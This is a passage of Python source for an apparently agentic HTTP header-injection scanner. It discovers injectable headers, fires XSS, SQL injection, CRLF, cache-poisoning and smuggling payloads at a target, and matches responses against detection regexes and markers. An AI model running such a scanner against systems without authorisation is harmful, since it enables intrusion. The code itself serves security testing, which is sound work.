        live_ok(f"Stack hints      : {stack_hints if stack_hints else 'none'}")
        if sec_missing:
            live_status(f"Missing security headers : {sec_missing}")
        live_ok(f"Pre-existing <script> tags: {len(script_tags)} "
                f"| inline events: {len(inline_events)}")

        # ── Header Discovery ─────────────────────────────────────────────────
        section("HEADER DISCOVERY")
        live_status("Scanning response headers and body for custom / "
                    "non-standard headers...")

        discovery_engine = HeaderDiscoveryEngine()
        discovered = discovery_engine.discover(
            baseline,
            existing_headers or DEFAULT_HEADERS,
        )

        # Categorise discoveries for the dashboard
        from_response = [d for d in discovered if d.source == "response_header"]
        from_known    = [d for d in discovered if d.source == "known_custom"]
        from_body     = [d for d in discovered
                         if d.source.startswith("body_hint")]

        live_ok(f"Found {len(discovered)} additional headers to test:")

        if from_response:
            dashboard_print(
                f"\n  {C['bold']}{C['yellow']}  ── Exposed in Response "
                f"({len(from_response)} headers){C['reset']}"
            )
            for d in from_response:
                dashboard_print(
                    f"    {C['green']}+{C['reset']} "
                    f"{C['bold']}{d.name:<35}{C['reset']} "
                    f"{C['dim']}{d.note}{C['reset']}"
                )

        if from_known:
            dashboard_print(
                f"\n  {C['bold']}{C['cyan']}  ── Known Custom Headers "
                f"({len(from_known)} headers){C['reset']}"
            )
            for d in from_known:
                dashboard_print(
                    f"    {C['cyan']}+{C['reset']} "
                    f"{C['bold']}{d.name:<35}{C['reset']} "
                    f"{C['dim']}{d.note}{C['reset']}"
                )

        if from_body:
            dashboard_print(
                f"\n  {C['bold']}{C['magenta']}  ── Discovered in HTML Body "
                f"({len(from_body)} headers){C['reset']}"
            )
            for d in from_body:
                dashboard_print(
                    f"    {C['magenta']}+{C['reset']} "
                    f"{C['bold']}{d.name:<35}{C['reset']} "
                    f"{C['dim']}{d.note} [{d.source}]{C['reset']}"
                )

        if not discovered:
            live_status("No additional custom headers discovered.")

        # Store discoveries in baseline for orchestrator to use
        baseline["discovered_headers"] = [
            {
                "name":      d.name,
                "source":    d.source,
                "affinity":  [v.value for v in d.affinity],
                "note":      d.note,
                "interesting": d.interesting,
            }
            for d in discovered
        ]

        return baseline


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 8b ── HEADER DISCOVERY ENGINE
#
#  Inspects the baseline response headers and discovers:
#    • Standard headers the site actually sends back (echoed request headers)
#    • Non-default custom headers  (X-App-*, X-Backend-*, X-Request-ID, etc.)
#    • Framework / platform headers  (X-Powered-By, X-Generator, etc.)
#
#  Discovered headers are added to the test queue with a sensible default
#  vuln-type affinity so they get tested even though they're not in the
#  hardcoded HEADER_AFFINITY map.
# ─────────────────────────────────────────────────────────────────────────────

# Headers that are standard HTTP infrastructure — not interesting to inject
_BORING_HEADERS = {
    "content-type", "content-length", "content-encoding",
    "transfer-encoding", "connection", "keep-alive",
    "date", "expires", "last-modified", "etag", "age",
    "vary", "accept-ranges", "cache-control", "pragma",
    "via", "upgrade", "trailer",
}

# Well-known custom / framework headers worth always testing
_INTERESTING_KNOWN = {
    "x-request-id",         "x-correlation-id",    "x-trace-id",
    "x-transaction-id",     "x-session-id",         "x-user-id",
    "x-app-version",        "x-api-version",        "x-build",
    "x-backend-server",     "x-served-by",          "x-origin-server",
    "x-upstream",           "x-cluster-client-ip",  "x-host",
    "x-forwarded-server",   "x-forwarded-proto",    "x-forwarded-scheme",
    "x-scheme",             "x-real-ip",            "x-original-ip",
    "x-client-ip",          "x-remote-ip",          "x-remote-addr",
    "x-proxyuser-ip",       "x-azure-clientip",     "x-fb-client-ip",
    "x-custom-ip-authorization",                    "x-originating-ip",
    "x-wap-profile",        "x-att-deviceid",       "x-uidh",
    "x-drupal-cache",       "x-varnish",            "x-hits",
    "x-runtime",            "x-request-start",      "x-queue-time",
    "x-response-time",      "x-powered-cms",        "x-content-type",
    "x-debug",              "x-debug-token",        "x-debug-token-link",
}

# Default affinity assigned to unknown custom headers
# (We don't know how they're processed, so test all three most likely vectors)
_CUSTOM_HEADER_DEFAULT_AFFINITY = [
    VulnType.XSS,
    VulnType.SQLI,
    VulnType.CRLF,
]


class HeaderDiscoveryEngine:
    """
    Discovers injectable headers from the baseline response.

    Three discovery passes:
      Pass 1 — Site-exposed response headers (X-* headers the server sends)
      Pass 2 – Known interesting headers not in default list
      Pass 3 – HTML body scan for header names hinted in meta tags / comments

    Returns a list of HeaderDiscovery objects, each with:
      name       : header name to inject
      source     : where it was discovered
      affinity   : which vuln types to test
      interesting: True if non-standard / custom
    """

    @dataclass
    class HeaderDiscovery:
        name:        str
        source:      str      # "response_header" | "known_custom" | "body_hint"
        affinity:    list
        interesting: bool = True
        note:        str  = ""

    def discover(self, baseline: dict, existing_headers: list) -> list:
        """
        Run all discovery passes and return new headers not already in
        existing_headers list.
        """
        existing_lower = {h.lower() for h in existing_headers}
        discovered: dict = {}   # name_lower → HeaderDiscovery

        resp_headers = {k.lower(): v
                        for k, v in baseline.get("headers", {}).items()}
        body = baseline.get("body", "")

        # ── Pass 1: Response headers exposed by the site ───────────────────────
        # Any X-* header the server sends back is potentially also processed
        # as a request header (e.g., the server reads X-Request-ID from the
        # request and uses it internally, then echoes it in the response).
        for hname, hval in resp_headers.items():
            if hname in _BORING_HEADERS:
                continue
            if hname in existing_lower:
                continue
            if hname in discovered:
                continue

            # Determine affinity — use known affinity if we have it,
            # otherwise fall back to the custom default
            known_norm = self._normalize_name(hname)
            affinity   = affinity_for(
                known_norm, default=_CUSTOM_HEADER_DEFAULT_AFFINITY)

            note = f"Exposed in response (value: {hval[:60]})"
            interesting = hname.startswith("x-") or hname not in {
                "server", "location", "www-authenticate", "set-cookie",
                "access-control-allow-origin", "strict-transport-security",
                "x-frame-options", "x-content-type-options",
                "content-security-policy", "referrer-policy",
            }

            discovered[hname] = self.HeaderDiscovery(
                name        = known_norm,
                source      = "response_header",
                affinity    = affinity,
                interesting = interesting,
                note        = note,
            )

        # ── Pass 2: Known custom/interesting headers not yet in test list ──────
        for hname in _INTERESTING_KNOWN:
            if hname in existing_lower:
                continue
            if hname in discovered:
                continue
            known_norm = self._normalize_name(hname)
            discovered[hname] = self.HeaderDiscovery(
                name        = known_norm,
                source      = "known_custom",
                affinity    = affinity_for(
                    known_norm, default=_CUSTOM_HEADER_DEFAULT_AFFINITY),
                interesting = True,
                note        = "Known injectable custom header",
            )

        # ── Pass 3: Body scan — header names hinted in HTML ───────────────────
        # Look for patterns like:
        #   <!-- X-Debug-Token: abc -->
        #   <meta name="x-request-id" ...>
        #   HTTP_X_FORWARDED_FOR  (PHP server var in source)
        body_lower = body.lower()

        # HTML meta headers
        for m in re.finditer(
                r'<meta[^>]+name=["\']?(x-[a-z0-9_-]+)["\']?',
                body_lower, re.IGNORECASE):
            hname = m.group(1)
            if hname not in existing_lower and hname not in discovered:
                discovered[hname] = self.HeaderDiscovery(
                    name        = self._normalize_name(hname),
                    source      = "body_hint_meta",
                    affinity    = _CUSTOM_HEADER_DEFAULT_AFFINITY,
                    interesting = True,
                    note        = "Found in HTML <meta> tag",
                )

        # HTML comments mentioning headers
        for m in re.finditer(
                r'<!--.*?(x-[a-z0-9_-]+)\s*:.*?-->',
                body_lower, re.IGNORECASE | re.DOTALL):
            hname = m.group(1)
            if hname not in existing_lower and hname not in discovered:
                discovered[hname] = self.HeaderDiscovery(
                    name        = self._normalize_name(hname),
                    source      = "body_hint_comment",
                    affinity    = _CUSTOM_HEADER_DEFAULT_AFFINITY,
                    interesting = True,
                    note        = "Found in HTML comment",
                )

        # PHP-style server vars (HTTP_X_SOMETHING → X-Something)
        for m in re.finditer(r'HTTP_(X_[A-Z_]+)', body):
            raw = m.group(1).replace("_", "-").lower()
            if raw not in existing_lower and raw not in discovered:
                discovered[raw] = self.HeaderDiscovery(
                    name        = self._normalize_name(raw),
                    source      = "body_hint_php_var",
                    affinity    = _CUSTOM_HEADER_DEFAULT_AFFINITY,
                    interesting = True,
                    note        = f"PHP server variable hint: HTTP_{m.group(1)}",
                )

        return list(discovered.values())

    @staticmethod
    def _normalize_name(raw: str) -> str:
        """Convert x-forwarded-for → X-Forwarded-For (Title-Case each part)."""
        return normalize_header_name(raw)


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 9 ── RESPONSE ANALYZER  (baseline-aware — no false positives)
# ─────────────────────────────────────────────────────────────────────────────

SQL_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL", r"Warning.*mysql_fetch", r"MySqlClient\.",
    r"ORA-\d{4,5}", r"Oracle.*error",
    r"Microsoft OLE DB Provider for SQL Server",
    r"Unclosed quotation mark", r"quoted string not properly terminated",
    r"SQLite3?::", r"PostgreSQL.*ERROR",
    r"ERROR:\s+syntax error at or near", r"pg_query\(\)",
    r"invalid input syntax for", r"SQLSTATE\[",
    r"Syntax error or access violation",
]

XSS_PATTERNS = [
    r"<script[^>]*>.*?</script>",
    r"onerror\s*=",
    r"onload\s*=",
    r"onfocus\s*=",
    r"ontoggle\s*=",
    r"javascript\s*:",
    r"<svg[^>]*onload",
    r"<img[^>]+onerror",
    r"eval\(atob\(",
    r"&#x61;&#x6C;&#x65;&#x72;&#x74;",
]

XSS_MARKERS = [
    "alert(", "<script", "</script>", "onerror=", "onload=",
    "onfocus=", "ontoggle=", "javascript:", "eval(", "atob(",
    "<svg", "<iframe", "<img src=x",
]

CRLF_WATCH_HEADERS = [
    "x-injected", "x-injected-header", "injected-header",
    "log-forged", "set-cookie",
]


class ResponseAnalyzer:

    def __init__(self, baseline: dict):
        self.baseline = baseline

    def analyze(self, resp: dict, vuln_type: VulnType,
                payload: str) -> list:
        """
        Returns list of Condition objects (empty = clean).
        All checks diff against baseline to prevent false positives.
        """
        dispatch = {
            VulnType.XSS:       self._xss,
            VulnType.SQLI:      self._sqli,
            VulnType.CRLF:      self._crlf,
            VulnType.CACHE:     self._cache,
            VulnType.SMUGGLING: self._smuggling,
        }
        fn = dispatch.get(vuln_type,
                          lambda r, p: [])
        return fn(resp, payload)

    # ── Snippet helper ────────────────────────────────────────────────────────
    def _snip(self, body: str, term: str, win: int = 120) -> str:
        idx = body.lower().find(term.lower())
        if idx == -1:
            return ""
        s = max(0, idx - win // 2)
        e = min(len(body), idx + len(term) + win // 2)
        return "..." + body[s:e].replace("\n", " ").strip() + "..."

    # ── XSS ──────────────────────────────────────────────────────────────────
    def _xss(self, r: dict, p: str) -> list:
        body      = r.get("body", "")
        base_body = self.baseline.get("body", "")
        conditions = []

        # 1. Verbatim payload reflected and not in baseline
        if p in body and p not in base_body:
            conditions.append(Condition(
                rule_name="xss_verbatim_reflection",
                indicator=f"Payload reflected verbatim: {self._snip(body, p)}",
                severity="HIGH",
                vuln_type=VulnType.XSS.value,
                confirmed=True,
            ))
            return conditions

        # 2. Injection markers reflected — NEW (not in baseline)
        for marker in XSS_MARKERS:
            if (marker.lower() in p.lower()
                    and marker.lower() in body.lower()
                    and marker.lower() not in base_body.lower()):
                conditions.append(Condition(
                    rule_name="xss_marker_reflection",
                    indicator=f"XSS marker `{marker}` reflected (new vs baseline)",
                    severity="HIGH",
                    vuln_type=VulnType.XSS.value,
                ))
                return conditions

        # 3. SSTI evaluation  {{7*7}} → 49
        ssti_probes = ("{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}")
        if any(mk in p for mk in ssti_probes):
            marker_present = any(mk in body for mk in ssti_probes)
            result_hit = re.search(r"(?<!\d)49(?!\d)", body)
            base_hit = re.search(r"(?<!\d)49(?!\d)", base_body)
            if (result_hit and not base_hit and not marker_present
                    and abs(len(body) - len(base_body)) <= 32):
                conditions.append(Condition(
                    rule_name="ssti_evaluation",
                    indicator="Possible template injection: probe evaluated to 49 "
                              "(verify manually)",
                    severity="HIGH",
                    vuln_type="SSTI",
                    confirmed=False,
                ))
                return conditions

        # 4. Regex pattern match — only NEW patterns not in baseline
        for pat in XSS_PATTERNS:
            in_resp = bool(re.search(pat, body, re.IGNORECASE | re.DOTALL))
            in_base = bool(re.search(pat, base_body, re.IGNORECASE | re.DOTALL))
            if in_resp and not in_base:
                m = re.search(pat, body, re.IGNORECASE | re.DOTALL)
                conditions.append(Condition(
                    rule_name="xss_new_pattern",
                    indicator=f"New XSS pattern detected (not in baseline): `{pat}` "
                              f"→ {m.group(0)[:60] if m else ''}",
                    severity="HIGH",
                    vuln_type=VulnType.XSS.value,
                ))
                return conditions

        return conditions

    # ── SQLi ──────────────────────────────────────────────────────────────────
    def _sqli(self, r: dict, p: str) -> list:
        body      = r.get("body", "")
        base_body = self.baseline.get("body", "")
        base_time = self.baseline.get("response_time", 0.5)
        status    = r.get("status_code", 0)
        rt        = r.get("response_time", 0.0)
        conditions = []

        # 1. Database error strings (new, not in baseline)
        for pat in SQL_ERROR_PATTERNS:
            in_resp = re.search(pat, body, re.IGNORECASE)
            in_base = re.search(pat, base_body, re.IGNORECASE)
            if in_resp and not in_base:
                conditions.append(Condition(
                    rule_name="sqli_error_response",
                    indicator=f"DB error pattern `{pat}`: {self._snip(body, in_resp.group(0))}",
                    severity="CRITICAL",
                    vuln_type=VulnType.SQLI.value,
                    confirmed=True,
                ))
                return conditions

        # 2. Unexpected HTTP 500 vs baseline
        if status == 500 and self.baseline.get("status_code", 200) != 500:
            conditions.append(Condition(
                rule_name="sqli_500_anomaly",
                indicator="HTTP 500 returned — baseline was non-500 (possible SQL error)",
                severity="HIGH",
                vuln_type=VulnType.SQLI.value,
            ))
            return conditions

        # 3. Time-based blind (response ≥ baseline + 4 seconds)
        if any(k in p.upper() for k in ("SLEEP", "WAITFOR", "DELAY",
                                         "BENCHMARK", "PG_SLEEP")):
            if rt >= max(base_time + 4.0, 4.0):
                conditions.append(Condition(
                    rule_name="sqli_time_based_blind",
                    indicator=f"Time-based SQLi: {rt:.2f}s vs baseline {base_time:.2f}s "
                              f"(delta: {rt - base_time:.2f}s)",
                    severity="CRITICAL",
                    vuln_type=VulnType.SQLI.value,
                    confirmed=True,
                ))

        return conditions

    # ── CRLF ──────────────────────────────────────────────────────────────────
    def _crlf(self, r: dict, p: str) -> list:
        resp_hdrs  = {k.lower(): v for k, v in r.get("headers", {}).items()}
        base_hdrs  = {k.lower(): v for k, v in
                      self.baseline.get("headers", {}).items()}
        conditions = []
        cookie_markers = ("injected=true", "admin=true", "crlf_test",
                          "cyart_test", "admin_login_success")

        for watch in CRLF_WATCH_HEADERS:
            if watch not in resp_hdrs:
                continue
            new_val = resp_hdrs[watch]
            if watch == "set-cookie":
                base_val = base_hdrs.get("set-cookie", "")
                if new_val == base_val:
                    continue
                if not any(marker in p.lower() and marker in new_val.lower()
                           for marker in cookie_markers):
                    continue
                conditions.append(Condition(
                    rule_name="crlf_cookie_injection",
                    indicator=f"Injected Set-Cookie via CRLF: {new_val}",
                    severity="MEDIUM",
                    vuln_type=VulnType.CRLF.value,
                    confirmed=True,
                ))
                continue
            if watch in base_hdrs and base_hdrs[watch] == new_val:
                continue
            conditions.append(Condition(
                rule_name="crlf_header_injection",
                indicator=f"CRLF injected header `{watch}` "
                          f"in response: {new_val}",
                severity="MEDIUM",
                vuln_type=VulnType.CRLF.value,
                confirmed=True,
            ))

        return conditions

    # ── Cache Poisoning ───────────────────────────────────────────────────────
    def _cache(self, r: dict, p: str) -> list:
        body       = r.get("body", "")
        base_body  = self.baseline.get("body", "")
        resp_hdrs  = {k.lower(): v for k, v in r.get("headers", {}).items()}
        base_xc    = self.baseline.get("x_cache", "").lower()
        conditions = []

        # 1. X-Cache HIT — new (poisoned cache)
        xc = resp_hdrs.get("x-cache", "").lower()
        if "hit" in xc and "hit" not in base_xc:
            conditions.append(Condition(
                rule_name="cache_hit_poisoned",
                indicator=f"X-Cache: HIT returned for poisoned payload "
                          f"(baseline had: {base_xc or 'no x-cache'})",
                severity="HIGH",
                vuln_type=VulnType.CACHE.value,
            ))

        # 2. Payload reflected in body (new, not in baseline)
        if p in body and p not in base_body:
            conditions.append(Condition(
                rule_name="cache_payload_reflection",
                indicator=f"Host payload reflected in body: {self._snip(body, p)}",
                severity="HIGH",
                vuln_type=VulnType.CACHE.value,
            ))

        # 3. Location header redirect to injected domain
        loc = resp_hdrs.get("location", "")
        base_loc = {k.lower(): v for k, v in
                    self.baseline.get("headers", {}).items()}.get("location", "")
        if "evil.com" in loc and "evil.com" not in base_loc:
            conditions.append(Condition(
                rule_name="cache_location_redirect",
                indicator=f"Location header redirects to injected domain: {loc}",
                severity="HIGH",
                vuln_type=VulnType.CACHE.value,
                confirmed=True,
            ))

        return conditions

    # ── Request Smuggling ─────────────────────────────────────────────────────
    def _smuggling(self, r: dict, p: str) -> list:
        status     = r.get("status_code", 0)
        base_status= self.baseline.get("status_code", 200)
        rt         = r.get("response_time", 0.0)
        base_rt    = self.baseline.get("response_time", 0.5)
        body       = r.get("body", "")
        conditions = []

        # 1. Unexpected 400/500 with TE manipulation
        if status in (400, 500) and base_status not in (400, 500):
            conditions.append(Condition(
                rule_name="smuggling_status_anomaly",
                indicator=f"HTTP {status} with TE manipulation "
                          f"(baseline was {base_status}) — possible CL.TE / TE.CL",
                severity="HIGH",
                vuln_type=VulnType.SMUGGLING.value,
            ))

        # 2. Significant response time delta with TE probe
        if rt >= base_rt + 5.0:
            conditions.append(Condition(
                rule_name="smuggling_timeout_delta",
                indicator=f"Response time {rt:.2f}s vs baseline {base_rt:.2f}s "
                          f"with TE manipulation — possible request desync",
                severity="MEDIUM",
                vuln_type=VulnType.SMUGGLING.value,
            ))

        # 3. Abnormal body length (server replying with unexpected content)
        base_len = self.baseline.get("body_length", 0)
        resp_len = r.get("body_length", 0)
        if (abs(resp_len - base_len) > 500
                and status not in (400, 500)):
            conditions.append(Condition(
                rule_name="smuggling_body_anomaly",
                indicator=f"Body length changed significantly: "
                          f"{base_len}B → {resp_len}B with TE probe",
                severity="LOW",
                vuln_type=VulnType.SMUGGLING.value,
            ))

        return conditions


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 10 ── CHAIN EXECUTOR
#  Builds and runs Chains for each (header, vuln_type) pair
# ─────────────────────────────────────────────────────────────────────────────

class ChainExecutor:

    def __init__(self, client: HTTPClient, analyzer: ResponseAnalyzer,
                 cfg: dict):
        self.client   = client
        self.analyzer = analyzer
        self.cfg      = cfg
        self._skip_map: dict = {}    # url → set of blocked headers (406)
        self._lock    = threading.Lock()
        self._req_count = 0

    def _inc_req(self) -> int:
        with self._lock:
            self._req_count += 1
            return self._req_count

    def execute_chain(self, chain: Chain, payloads: list,
                      delay: float = 0.3) -> Chain:
        """
        Run all payloads in a Chain.
        Each payload → ChainNode(Action + Observation).
        """
        url    = chain.asset.url
        header = chain.asset.header

        # Check skip map
        with self._lock:
            skip = self._skip_map.get(url, set())
        if header in skip:
            live_skip(header, "blocked (406 from previous test)")
            return chain

        for payload in payloads:
            action = Action(
                asset       = chain.asset,
                vuln_type   = chain.vuln_type,
                payload     = payload,
                method      = "GET",
            )
            node = ChainNode(
                node_id = str(uuid.uuid4())[:8],
                action  = action,
            )

            # Live dashboard output
            live_test(header, chain.vuln_type.value, payload)
            req_n = self._inc_req()

            # Execute action → produce observation
            resp = self.client.send(url, header, payload)
            action.headers_sent = resp.get("headers_sent", {})

            if resp.get("error") == "TIMEOUT":
                # Timeout can indicate time-based SQLi or smuggling
                obs = Observation(
                    action           = action,
                    status_code      = 0,
                    response_time    = self.cfg.get("timeout", 10),
                    response_headers = {},
                    body_length      = 0,
                    body_snippet     = "",
                )
            elif resp.get("error") == "INVALID_HEADER_VALUE":
                live_skip(header, f"payload not sendable via requests: "
                                  f"{safe_text(payload, 45)!r}")
                node.observation = Observation(
                    action=action, status_code=0, response_time=0.0,
                    response_headers={}, body_length=0, body_snippet="",
                )
                chain.add_node(node)
                time.sleep(delay)
                continue
            elif resp.get("status_code", 0) == 0:
                # Connection error
                node.observation = Observation(
                    action=action,
                    status_code=0,
                    response_time=resp.get("response_time", 0.0),
                    response_headers={},
                    body_length=0,
                    body_snippet="",
                )
                chain.add_node(node)
                time.sleep(delay)
                continue
            else:
                obs = Observation(
                    action           = action,
                    status_code      = resp["status_code"],
                    response_time    = resp["response_time"],
                    response_headers = resp["headers"],
                    body_length      = resp["body_length"],
                    body_snippet     = resp["body"][:300],
                )

            # Context learning: 406 = server rejects this header entirely
            if resp.get("status_code") == 406:
                with self._lock:
                    self._skip_map.setdefault(url, set()).add(header)
                live_skip(header, "406 Not Acceptable — marking as blocked")
                node.observation = obs
                chain.add_node(node)
                break

            # Analyze response (produces Conditions)
            conditions = self.analyzer.analyze(resp, chain.vuln_type, payload)
            obs.conditions = conditions
            obs.detected   = len(conditions) > 0
            node.observation = obs
            chain.add_node(node)

            if obs.detected:
                for cond in conditions:
                    sev = cond.severity
                    live_finding(sev, header, chain.vuln_type.value,
                                 cond.indicator)

            time.sleep(delay + random.uniform(0, 0.2))

        return chain


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 11 ── AGENT ORCHESTRATOR  (AgentRun)
# ─────────────────────────────────────────────────────────────────────────────

class HeaderInjectionAgent:
    """
    Main agent — implements the full agentic loop:
    AgentRun → performs Chains → ChainNode(Action → Observation)
    """

    def __init__(self, cfg: dict):
        self.cfg        = cfg
        self.client     = HTTPClient(cfg)
        self.mutator    = PayloadMutationEngine()
        self.baseline_engine = BaselineEngine(self.client)

    def _build_payload_map(self, file_payloads: dict, limits: dict) -> dict:
        """
        Build the final payload map per VulnType.

        FIX: --sqli N now ONLY limits GENERATED payloads.
             File payloads are ALWAYS fully included — user explicitly provided them.

        Final order: [file_payloads] + [generated_payloads_up_to_N]
        No deduplication between file and generated so all file payloads are preserved.
        """
        result = {}
        for vt in VulnType:
            if vt.value in self.cfg.get("disabled_types", []):
                continue

            limit = limits.get(vt, None)

            # ── Generated payloads — limit applies HERE only ───────────────────
            generated = self.mutator.get_all_payloads(vt, limit)

            # ── File payloads — NEVER limited, always fully included ───────────
            from_file = file_payloads.get(vt, []) if file_payloads else []

            # ── Merge: file first (priority), then generated (deduplicated) ────
            # Use dict.fromkeys to deduplicate while preserving order
            # File payloads take priority — if same payload in both, file wins
            combined = list(dict.fromkeys(from_file + generated))

            # ── Dashboard feedback ─────────────────────────────────────────────
            if from_file:
                live_ok(
                    f"{vt.value:<24} → "
                    f"{C['green']}{len(from_file)} from file{C['reset']} + "
                    f"{C['cyan']}{len(generated)} generated{C['reset']} = "
                    f"{C['bold']}{len(combined)} total{C['reset']}"
                    + (f" (generated limited to {limit})" if limit else "")
                )

            result[vt] = combined
        return result

    def _classify_endpoint(self, url: str) -> str:
        lo = url.lower()
        if any(x in lo for x in ["/api/", ".json", ".xml", "/graphql", "/rest/"]):
            return "api"
        if any(x in lo for x in ["/cdn-cgi/", "/assets/", "/static/",
                                  ".css", ".js", ".png", ".woff"]):
            return "cdn_or_static"
        return "html_page"

    def _priority_types(self, endpoint_type: str) -> list:
        return {
            "html_page":     [VulnType.XSS, VulnType.CACHE,
                              VulnType.CRLF, VulnType.SQLI],
            "api":           [VulnType.SQLI, VulnType.CRLF,
                              VulnType.XSS],
            "cdn_or_static": [VulnType.CACHE, VulnType.SMUGGLING],
        }.get(endpoint_type, list(VulnType))

    def run(self, target_url: str, headers_to_test: list,
            file_payloads: dict, limits: dict) -> AgentRun:

        banner()

        headers_to_test = list(dict.fromkeys(
            normalize_header_name(h) for h in headers_to_test))
        explicit_headers = set(headers_to_test)
        file_types = {vt for vt, vals in (file_payloads or {}).items() if vals}
        affinity_map = {normalize_header_name(k): v
                        for k, v in HEADER_AFFINITY.items()}

        # ── Create AgentRun ───────────────────────────────────────────────────
        run = AgentRun(
            run_id    = str(uuid.uuid4())[:12],
            target    = target_url,
            started   = datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            baseline  = {},
        )

        # ── Capture Baseline  (also runs Header Discovery) ────────────────────
        baseline = self.baseline_engine.capture(target_url,
                                                existing_headers=headers_to_test)
        if not baseline:
            live_error("Baseline capture failed — aborting.")
            return run
        run.baseline = baseline

        # ── Merge discovered headers into test list ───────────────────────────
        discovered_raw = baseline.get("discovered_headers", [])
        new_headers    = []

        for d in discovered_raw:
            if not d.get("interesting", True):
                continue
            hname = normalize_header_name(d["name"])
            if hname not in headers_to_test and hname not in new_headers:
                new_headers.append(hname)
                if hname in affinity_map:
                    continue
                affinity_map[hname] = [
                    vt for vt in VulnType
                    if vt.value in d.get("affinity",
                                          _CUSTOM_HEADER_DEFAULT_AFFINITY)
                ] or list(_CUSTOM_HEADER_DEFAULT_AFFINITY)

        if new_headers:
            section("DISCOVERED HEADERS ADDED TO TEST QUEUE")
            for h in new_headers:
                aff = [v.value for v in affinity_for(h, affinity_map)]
                live_ok(f"{C['bold']}{h:<35}{C['reset']} "
                        f"{C['dim']}affinity → {aff}{C['reset']}")
            headers_to_test = headers_to_test + new_headers
        else:
            live_status("No new headers added from discovery.")

        # ── Build payload map ─────────────────────────────────────────────────
        payload_map = self._build_payload_map(file_payloads, limits)

        # ── Setup Analyzer ────────────────────────────────────────────────────
        analyzer = ResponseAnalyzer(baseline)
        executor = ChainExecutor(self.client, analyzer, self.cfg)

        # ── Classify endpoint ─────────────────────────────────────────────────
        ep_type   = self._classify_endpoint(target_url)
        prio_types = self._priority_types(ep_type)

        section(f"SCANNING  {target_url}  [{ep_type.upper()}]")
        live_status(f"Headers to test : {len(headers_to_test)}")
        live_status(f"Attack vectors  : {[v.value for v in prio_types]}")
        live_status(f"Threads         : {self.cfg.get('threads', 3)}")

        dashboard_print(
            f"\n  {C['dim']}{'Header':<22} {'VulnType':<24} Payload{C['reset']}"
        )
        dashboard_print(f"  {'─' * 75}")

        # ── Build all Chains ──────────────────────────────────────────────────
        chains_to_run: list = []

        for header in headers_to_test:
            affinity = list(affinity_for(header, affinity_map))
            if header in explicit_headers:
                affinity = list(dict.fromkeys(
                    affinity + [vt for vt in file_types if vt in payload_map]))
            target_types = [vt for vt in affinity
                            if vt in payload_map
                            and (vt in prio_types or vt in file_types)]
            if not target_types:
                target_types = [vt for vt in affinity if vt in payload_map]

            for vt in target_types:
                payloads = payload_map.get(vt, [])
                if not payloads:
                    continue
                asset = Asset(url=target_url, header=header)
                chain = Chain(
                    chain_id  = str(uuid.uuid4())[:8],
                    vuln_type = vt,
                    asset     = asset,
                )
                chains_to_run.append((chain, payloads))

        # ── Execute Chains (threaded) ─────────────────────────────────────────
        delay   = self.cfg.get("delay", 0.3)
        threads = self.cfg.get("threads", 3)

        def _run_chain(args):
            chain, payloads = args
            return executor.execute_chain(chain, payloads, delay)

        with ThreadPoolExecutor(max_workers=threads) as pool:
            futures = {pool.submit(_run_chain, args): args
                       for args in chains_to_run}
            for future in as_completed(futures):
                try:
                    completed_chain = future.result()
                    run.performs(completed_chain)
                except Exception as exc:
                    live_error(f"Chain error: {exc}")

        return run


# ─────────────────────────────────────────────────────────────────────────────
#  SECTION 12 ── REPORTER  (JSON · TXT · Console summary)
# ─────────────────────────────────────────────────────────────────────────────

class Reporter:

    AGENT_ID = f"HeaderInjection_Detector_Agent18_CyArt_v{VERSION}"

    def __init__(self, run: AgentRun):
        self.run = run

    def _all_conditions(self) -> list:
        """Flatten all detected Conditions from the AgentRun."""
        findings = []
        for chain in self.run.chains:
            for node in chain.nodes:
                if node.observation and node.observation.detected:
                    for cond in node.observation.conditions:
                        findings.append({
                            "header":        chain.asset.header,
                            "vuln_type":     chain.vuln_type.value,
                            "payload":       node.action.payload,
                            "severity":      cond.severity,
                            "indicator":     cond.indicator,
                            "rule":          cond.rule_name,
                            "confirmed":     cond.confirmed,
                            "status_code":   node.observation.status_code,
                            "response_time": node.observation.response_time,
                        })
        return sorted(findings,
                      key=lambda x: SEV_ORDER.get(x["severity"], 9))

    def print_summary(self) -> None:
        findings = self._all_conditions()
        total    = len(findings)
        confirmed= sum(1 for f in findings if f["confirmed"])
        W = 90

        section("SCAN RESULTS")
        dashboard_print(
            f"\n  {C['bold']}Total Findings : {total}{C['reset']}  │  "
            f"{C['green']}Confirmed : {confirmed}{C['reset']}  │  "
            f"{C['yellow']}Suspected : {total - confirmed}{C['reset']}"
        )
        for sev in ("CRITICAL", "HIGH", "MEDIUM", "LOW"):
            cnt = sum(1 for f in findings if f["severity"] == sev)
            if cnt:
                sc = SEV_COL.get(sev, C["reset"])
                dashboard_print(f"  {sc}{sev:<10}{C['reset']} : {cnt}")

        if not findings:
            dashboard_print(f"\n  {C['green']}No findings detected.{C['reset']}")
            return

        dashboard_print(f"\n  {'─' * W}")
        dashboard_print(
            f"  {'#':<4} {'SEV':<10} {'VULN TYPE':<22} "
            f"{'HEADER':<22} {'CONFIRMED':<11} INDICATOR"
        )
        dashboard_print(f"  {'─' * W}")

        for i, f in enumerate(findings, 1):
            sc   = SEV_COL.get(f["severity"], C["reset"])
            conf = "YES" if f["confirmed"] else "MAYBE"
            ind  = safe_text(f["indicator"], 55)
            dashboard_print(
                f"  {i:<4} {sc}{f['severity']:<10}{C['reset']} "
                f"{safe_text(f['vuln_type']):<22} {safe_text(f['header']):<22} "
                f"{sc}{conf:<9}{C['reset']} {ind}"
            )

        dashboard_print(f"  {'─' * W}")

        # Print curl commands for manual verification
        section("MANUAL VERIFICATION COMMANDS")
        for f in findings[:10]:   # top 10
            dashboard_print(
                f"  {C['dim']}curl -v -H \"{safe_text(f['header'])}: "
                f"{safe_text(f['payload'], 60)}\" "
                f"{safe_text(self.run.target)}{C['reset']}"
            )

    def save_json(self, path: str) -> None:
        findings = self._all_conditions()
        doc = {
            "agent_id":     self.AGENT_ID,
            "run_id":       self.run.run_id,
            "target":       self.run.target,
            "started":      self.run.started,
            "completed":    datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "baseline": {
                "status_code":        self.run.baseline.get("status_code"),
                "server":             self.run.baseline.get("server"),
                "response_time":      self.run.baseline.get("response_time"),
